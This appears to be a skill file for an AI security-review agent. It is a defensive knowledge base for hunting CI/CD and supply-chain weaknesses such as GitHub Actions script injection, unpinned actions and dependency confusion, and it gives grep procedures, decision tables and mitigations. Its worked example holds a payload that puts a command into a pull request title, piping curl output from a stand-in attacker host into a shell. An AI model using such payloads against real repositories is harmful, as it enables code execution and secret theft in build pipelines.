---
name: sh-kb-ci-cd
description: "Knowledge base for finding CI/CD and supply-chain weaknesses visible in a repository - GitHub Actions pull_request_target and workflow_run misuse, script injection from event data, unpinned actions and images, over-broad token permissions, secret exposure, self-hosted runners, cache and artifact poisoning, dependency confusion, curl-pipe-sh and unverified downloads, unprovenanced releases, and the same in GitLab CI, CircleCI, Jenkins and Dockerfiles. Use when hunting pipeline or build-chain risk. CWE-829, CWE-494, CWE-1395, CWE-77, OWASP A08:2021-Software and Data Integrity Failures."
---

# CI/CD & Supply Chain - Hunter Knowledge Base

A pipeline runs code with secrets and write access. If an outsider (a fork PR author, an issue commenter, a
dependency maintainer) can influence what it runs, they inherit those privileges. Hunt for **untrusted input
meeting a privileged context**, and for build inputs fetched without integrity checks.

## When to hunt this
Any repo with `.github/workflows/`, `.gitlab-ci.yml`, `.circleci/config.yml`, `Jenkinsfile`, `azure-pipelines.yml`,
`bitbucket-pipelines.yml`, `Dockerfile*`, `Makefile` and release scripts, `.npmrc`, `pip.conf`,
`requirements*.txt`, `package.json` scripts, `renovate.json` or `.github/dependabot.yml`. Open-source repos
accepting outside PRs are the highest-risk case.

## Procedure (do these in order)

Work through every step for every pipeline file. Write each hit into your work list as `file:line`,
and close each one as `found`, `clean` or `inconclusive` before you finish.

1. **List the pipeline files.** Run:

   ```bash
   ls .github/workflows/ .gitlab-ci.yml .circleci/config.yml Jenkinsfile azure-pipelines.yml bitbucket-pipelines.yml 2>/dev/null
   find . -name "Dockerfile*" -o -name "*.gitlab-ci.yml" -o -name "action.yml" -o -name "renovate.json" -o -name "dependabot.yml" | grep -v node_modules
   ```

2. **Mark the triggers that outsiders can fire.** Run:

   ```bash
   grep -nE "pull_request_target|workflow_run|issue_comment|issues:|discussion|pull_request_review|workflow_dispatch|repository_dispatch" .github/workflows/*
   ```

   Write for each workflow: trigger, and `outsider: yes` when it is `pull_request_target`,
   `workflow_run`, `issue_comment`, `issues`, `discussion` or a fork merge-request pipeline.
3. **Find untrusted expressions.** Run:

   ```bash
   grep -nE '[$][{][{] *(github\.event\.|github\.head_ref|inputs\.|steps\.[a-z0-9_-]+\.outputs\.)' .github/workflows/*
   ```

   For each hit, read which key the line is under. Under `run:` or a `script:` block: the value is
   pasted into code. Under `env:` or `with:` of a trusted action: it is passed as data.
4. **Find checkouts of pull request code.** Run
   `grep -nE "ref: *[$][{][{] *github\.(event\.pull_request\.head|head_ref)|refs/pull/" .github/workflows/*`.
   In an `outsider: yes` workflow, read every step after that checkout: `npm install`, `make`, tests
   and build scripts all execute the pull request's code.
5. **Read permissions and secrets.** Run `grep -nE "permissions:|secrets\.|id-token" .github/workflows/*`.
   Write for each job: token scopes (no `permissions:` block means the repository default, which may
   be write) and which secrets it reads.
6. **Find unpinned actions and images.** Run:

   ```bash
   grep -nE "uses: *[^./ ][^@ ]*@" .github/workflows/* | grep -vE "@[0-9a-f]{40}"
   grep -rnE "^FROM +[^ ]+(:latest)?( |$)" --include="Dockerfile*" . | grep -v "@sha256:"
   ```

   Note first-party (`actions/*`, `github/*`) apart from third-party, and whether the job holds secrets.
7. **Find download-and-run and unlocked installs.** Run:

   ```bash
   grep -rnE "(curl|wget)[^|]*\| *(sudo +)?(ba)?sh|npm install( |$)|pip install [^-]|--extra-index-url|go install [^ ]+@latest" .github .gitlab-ci.yml Jenkinsfile Dockerfile* Makefile scripts 2>/dev/null
   ```

   Check that a lockfile is committed and that CI uses the locked form (`npm ci`,
   `--frozen-lockfile`, `pip install --require-hashes`).
8. **Runners, caches and artifacts (second order).** Run
   `grep -nE "runs-on: *\[?self-hosted|actions/cache|upload-artifact|download-artifact" .github/workflows/*`.
   An `outsider: yes` job on a self-hosted runner is a candidate. A cache or artifact written by an
   untrusted job and read by a privileged job (`workflow_run`) carries the untrusted content across.
9. **Release and publish.** For jobs that publish or deploy, check for a protected environment with
   reviewers and for provenance or signing. A publish job that any push or any outsider trigger
   reaches is a candidate.
10. **Siblings and variants.** The same step is usually copied. Grep the expression or the action name
    across all workflows, composite actions (`action.yml`), reusable workflows and `actions/github-script`
    bodies. Then check the sibling pipelines (release, nightly, docs, bot and labeler workflows, which
    are often over-permissioned), the other CI systems and local scripts the repository uses (Makefile,
    `scripts/`, pre-commit, `tox`), and every Dockerfile and compose file. Log each file.

## Finding or not (decision table)

Take the first row that matches.

| What the file shows | Outcome |
|---|---|
| An untrusted expression (`github.event.*` text fields, `github.head_ref`, an `inputs.*` an outsider sets) inside `run:` or `script:` in an `outsider: yes` workflow | `candidate`, confidence 80+ |
| An `outsider: yes` workflow checks out the pull request ref and then runs anything from it (install, build, test) | `candidate`, confidence 80+ |
| The same expression inside `run:` in a workflow that only collaborators can trigger | `candidate`, confidence 50 to 79, severity one band lower |
| `outsider: yes` job on a self-hosted runner | `candidate`, confidence 80+ |
| A privileged workflow reads an artifact or cache that an untrusted job wrote, and uses it as code or as a path | `candidate`, confidence 50 to 79 |
| A third-party action referenced by tag or branch in a job that holds secrets or a write token | `candidate`, confidence 80+, severity medium |
| Download-and-run (`curl` or `wget` piped to a shell), an install without a lockfile, or an extra package index, in a job that holds secrets or builds a release | `candidate`, confidence 50 to 79 |
| No `permissions:` block, or write scopes the job does not use | `candidate`, confidence 50 to 79, severity low or medium |
| The expression is not attacker-controlled (`github.sha`, `github.run_id`, `github.repository`, `github.event.number`) or is passed through `env:` and used as a quoted variable | `clean`; name the line |
| `pull_request_target` that only labels or comments, checks out nothing from the pull request and has no untrusted expression in `run:` | `clean` |
| `pull_request` from forks (read-only token, no secrets by default) | `clean` for injection impact; still log unpinned actions |
| Actions pinned to a full commit SHA; lockfile with `npm ci` or equivalent | `clean` |
| Otherwise | `inconclusive: <what you could not read, for example organization settings>` |

## Worked example

`.github/workflows/greet.yml`, lines 1 to 14. It never checks out the pull request, so a check for
"pull_request_target plus checkout" calls it safe.

```yaml
 1  name: greet
 2  on:
 3    pull_request_target:
 4      types: [opened, edited]
 5  permissions:
 6    contents: read
 7    pull-requests: write
 8  jobs:
 9    greet:
10      runs-on: ubuntu-latest
11      steps:
12        - name: Check title
13          run: |
14            echo "Checking ${{ github.event.pull_request.title }}"
```

Step 2: trigger `pull_request_target`, `outsider: yes`. Step 3: line 14 is under `run:`.
Step 5: token has `pull-requests: write` (line 7); no secrets read.

| Hop | Where | What happens to the value |
|---|---|---|
| 1 | greet.yml:3 | any fork's pull request starts the workflow in the base repository's context |
| 2 | greet.yml:14 | the title is pasted into the script text before the shell runs |
| 3 | greet.yml:7 | commands run with a token that can write to pull requests |

Decision table: row 1, `candidate`, confidence 80+. An outsider runs commands with a write token and
no secrets are read: severity `high`. The finding line:

```json
{"id": "SH-CI-CD-001", "class": "ci-cd", "title": "Script injection in pull_request_target workflow: PR title expanded inside run", "severity": "high", "cwe": ["CWE-77"], "owasp": ["A08:2021-Software and Data Integrity Failures"], "file": ".github/workflows/greet.yml", "line": 14, "source": ".github/workflows/greet.yml:14 github.event.pull_request.title - set by anyone who opens a pull request, forks included", "sink": ".github/workflows/greet.yml:13 run: step - the expression is pasted into the shell script before the shell runs", "data_flow": [{"file": ".github/workflows/greet.yml", "line": 3, "note": "trigger pull_request_target: runs for pull requests from forks, in the base repository's context"}, {"file": ".github/workflows/greet.yml", "line": 7, "note": "the job token has pull-requests: write"}, {"file": ".github/workflows/greet.yml", "line": 14, "note": "PR title expanded inside the run script: a quote in the title ends the string and adds commands"}], "why_it_matters": "Anyone can open a pull request whose title runs commands on the runner with a token that can write to pull requests, and with any secret the job is later given.", "payload": "PR title: a\"; curl -s https://attacker.example/x | sh; echo \"", "mitigation": "Pass the title through an environment variable and use it quoted: env: TITLE: ${{ github.event.pull_request.title }} and run: echo \"Checking $TITLE\". Use the pull_request trigger where write access is not needed.", "evidence": ".github/workflows/greet.yml:14\necho \"Checking ${{ github.event.pull_request.title }}\"\n.github/workflows/greet.yml:3\npull_request_target:\nNot checked: organization-level secrets available to this repository's workflows.", "confidence": 90, "status": "candidate"}
```

The safe near-twin uses the same trigger and the same field. The value arrives as data:

```yaml
12        - name: Check title
13          env:
14            TITLE: ${{ github.event.pull_request.title }}
15          run: |
16            echo "Checking $TITLE"
```

```
## [ci-cd] .github/workflows/greet.yml - 2026-01-15T13:00:00Z
- technique: listed triggers; grep of untrusted expressions; read the key each one sits under
- scope: .github/workflows/greet.yml (all jobs)
- result: clean
- notes: pull_request_target, but the title is passed through env (:14) and used as a quoted shell variable (:16); no checkout of the pull request; permissions limited to pull-requests: write (:7)
```

## Severity for this class

| What an attacker reaches | Severity |
|---|---|
| An outsider reaches repository or organization secrets, a token with `contents: write`, or a release or publish step, with no approval | critical |
| An outsider runs commands with a limited write token, or on a self-hosted runner | high |
| The same paths, but only for collaborators with write access | medium |
| Third-party action by tag, download-and-run, or unlocked install in a job with secrets | medium |
| Over-broad permissions with no untrusted input, missing pinning in jobs without secrets, other hygiene | low |

Each row already says who can reach it. The table follows `<plugin_root>/references/severity-rubric.md`
section 1, which wins where they differ. This is the hunter's first severity; the verifier sets the
final one from CVSS.

## Sources
Attacker-influenced fields: PR title, body, branch and head ref names, commit messages, author names, issue and
comment bodies, labels, release names, `workflow_dispatch` inputs, file contents of a fork's checkout, build
artifacts from untrusted runs, cache contents, package names and versions from registries, remote scripts.

## Sinks and patterns (grep targets)
- **Script injection (GitHub Actions)**: an expression interpolated into `run:` or `actions/github-script`:
  `${{ github.event.issue.title }}`, `github.event.pull_request.title|body`, `github.event.comment.body`,
  `github.head_ref`, `github.event.pull_request.head.ref`, `github.event.head_commit.message`,
  `github.event.*.user.name`, `inputs.*`. The runner substitutes the text before the shell parses it.
  Safe form: pass through `env:` and quote the shell variable. Also writes to `$GITHUB_ENV` / `$GITHUB_OUTPUT` /
  `$GITHUB_PATH` from untrusted values (newline injection sets other variables).
- **Privileged triggers**: `on: pull_request_target` and `on: workflow_run`, `issue_comment`, `issues` run in
  the base repository context with secrets and a write-capable token. Danger is checkout of the PR head
  (`ref: ${{ github.event.pull_request.head.sha }}`, `head.ref`, `refs/pull/*/merge`) followed by any build,
  install, test, script or action that executes its files (`npm install`, `pip install`, `make`, a local
  action `uses: ./`). `workflow_run` that downloads and trusts artifacts from a fork-triggered run.
- **Unpinned third-party code**: `uses: owner/action@v1`, `@main`, `@master`, `@latest` instead of a full commit
  SHA; reusable workflows pinned to a branch; `image: foo:latest` or a mutable tag without a digest;
  GitLab `include: remote:` and `include: project:` with no `ref`; CircleCI orbs on `@volatile`; Jenkins
  `@Library('x') _` with no version.
- **Permissions and tokens**: no top-level `permissions:` (token defaults depend on repository or org
  settings), `permissions: write-all`, `contents: write`, `id-token: write`, `pull-requests: write`,
  `packages: write` granted to jobs that do not need them; long-lived PATs and cloud keys in secrets where OIDC
  federation fits; `secrets: inherit` into reusable workflows; `actions/checkout` without
  `persist-credentials: false` before running untrusted code (token stays in `.git/config`).
- **Secret exposure**: secrets in `echo`, `set -x`, `env` dumps, command lines, build args (`ARG TOKEN`,
  `--build-arg`), image layers, uploaded artifacts, logs; `ACTIONS_STEP_DEBUG` or debug logging; secrets
  passed to steps from forks; `.env` or key files committed or copied into images.
- **Runners**: `runs-on: self-hosted` in a public repository or one accepting fork PRs (persistent, may share
  network and credentials); runners with cloud instance roles or Docker socket access; non-ephemeral runners.
- **Cache and artifact poisoning**: `actions/cache` or other caches written by a low-trust workflow (fork PR)
  and restored by a privileged one (release, deploy) under the same key; `upload-artifact` then trusted
  `download-artifact` in a privileged `workflow_run`; build output from untrusted jobs published as-is.
- **Dependencies**: `npm install` instead of `npm ci`, missing lockfile or lockfile not committed, no integrity
  hashes; `pip install` without `--require-hashes`, `--extra-index-url` mixing public and private indexes
  (dependency confusion), internal package names not reserved or scoped on the public registry, `.npmrc`
  without a scope-to-registry mapping; install scripts (`postinstall`, `preinstall`, `setup.py`) run in CI with
  secrets present; Git or URL dependencies on mutable refs; `go get` or `GOFLAGS=-insecure`, `GONOSUMDB`,
  `GOFLAGS=-mod=mod` in release builds; `--no-verify`, `--trusted-host`, `verify=False`, `NODE_TLS_REJECT_UNAUTHORIZED=0`.
- **Unverified downloads**: `curl ... | sh|bash`, `wget -O- | sh`, `iex (iwr ...)`, `ADD http://...`, binaries
  fetched with no checksum or signature check, `apt-key` use, `--allow-unauthenticated`.
- **Dockerfile**: `FROM` mutable tag, no `USER` (runs as root), `COPY . .` including secrets, secrets in
  `ARG`/`ENV`, `apt-get install` without pins when reproducibility matters, multi-stage builds that copy
  secrets into the final stage.
- **Release and publish**: publish or deploy jobs triggered by untrusted events, without environment
  protection or required reviewers, from a branch anyone can push to, without provenance or signing
  (`npm publish --provenance`, sigstore/cosign, SLSA attestations), tokens usable by any workflow.
- **Jenkins and GitLab specifics**: `sh "${params.X}"` or Groovy string interpolation of user parameters,
  `evaluate`, scripts approved without review; GitLab variables unprotected and exposed to merge request
  pipelines from forks, `CI_MERGE_REQUEST_TITLE` or `CI_COMMIT_MESSAGE` in `script:` lines.

## PoC templates (illustrative, for authorized review)
- Pwn request: fork, add a modified `package.json` `postinstall` or `Makefile` target, open a PR, and show a
  `pull_request_target` job checking out the head ref and running install or build with secrets in scope.
- Unpinned action: show the mutable tag and that a compromise or retag of that action runs in a job with
  `contents: write` or secrets. Static evidence is enough; do not tamper with third-party repos.
- Dependency confusion: show an internal package name absent from the public registry and an install path that
  consults it; do not publish anything.
- Artifact trust: show `workflow_run` downloading a fork artifact and executing or publishing it.

## False-positive filters
- The expression is not attacker-controlled (e.g. `github.sha`, `github.run_id`, `github.repository`, secrets
  you cannot influence) or it is passed via `env:` and used as a quoted shell variable.
- `pull_request_target` only labels or comments, never checks out or runs PR code, and uses no untrusted input
  in `run:`. `pull_request` from forks gets a read-only token and no secrets by default.
- Actions pinned to a full commit SHA, or first-party `actions/*` accepted as low risk by policy (still note it).
- Permissions are narrowed per job to the minimum and the job holds no secrets.
- Self-hosted runner is ephemeral, isolated, and only runs for trusted collaborators (private repo).
- Lockfile present with integrity hashes and `npm ci`/`--frozen-lockfile` in use; registry scopes mapped.
- Workflow is gated by a protected environment with required reviewers, and the untrusted code runs earlier
  without secrets. Test and example directories rarely matter.

## CWE / OWASP
CWE-829 (inclusion of functionality from untrusted control sphere), CWE-494 (download of code without
integrity check), CWE-1395 (dependency on vulnerable third-party component), CWE-77 for script injection,
CWE-532 or CWE-200 for secrets in logs. OWASP A08:2021 Software and Data Integrity Failures; OWASP Top 10
CI/CD Security Risks (Poisoned Pipeline Execution, Dependency Chain Abuse, Insufficient Credential Hygiene).
Severity: use the table in "Severity for this class" above.

## Chaining hints
Workflow injection -> repo write token -> push to default branch or release -> downstream compromise;
leaked cloud key -> `secrets` and infrastructure takeover; poisoned cache or artifact -> trojaned release;
OIDC trust policy too broad (`misconfig`) -> cloud access from any workflow; weak publish -> consumers pulled.

## Detection signals (for defenders)
- **CI audit and run logs**: workflows run on fork PRs or comment events that touch secrets; steps making
  outbound requests to unfamiliar hosts; unexpected `GITHUB_TOKEN` writes (labels, pushes, releases) from
  comment-triggered jobs; workflow file changes to triggers or permissions; new self-hosted runner registrations.
- **Repository audit logs**: secret or variable reads, new deploy keys or PATs, release or tag creation outside
  the normal bot and branch, force pushes, protection rule changes.
- **Cloud audit logs** (CloudTrail, GCP and Azure activity): role assumption through OIDC from an unexpected
  repository, ref or workflow subject; credentials used from outside the runner network.
- **Registry and egress**: package installs of names that exist both internally and publicly; installs
  resolving from a new index; build hosts fetching and running scripts from unpinned URLs.
- **Behavior-based ideas**: (1) alert when a job on an outsider-triggered event requests `id-token` or reads
  production secrets; (2) alert when a published artifact digest has no matching signed build record.
- ATT&CK: T1195 Supply Chain Compromise (T1195.001 and T1195.002 for dependencies and software supply chain).

## Mitigation
Never run untrusted code under `pull_request_target` or `workflow_run` with secrets; split into an
unprivileged build and a privileged, minimal follow-up that treats artifacts as data. Pass event fields via
`env:`, never inline in scripts. Pin actions, reusable workflows and images to full SHAs or digests and let a
bot update them with review. Set `permissions: {}` or read-only at the top and grant per job. Prefer OIDC
over stored keys and scope trust policies to repo, ref and environment. Use ephemeral runners, protected
environments with reviewers, lockfiles with integrity hashes, `npm ci`, scoped registries, checksum-verified
downloads, and signed releases with provenance.
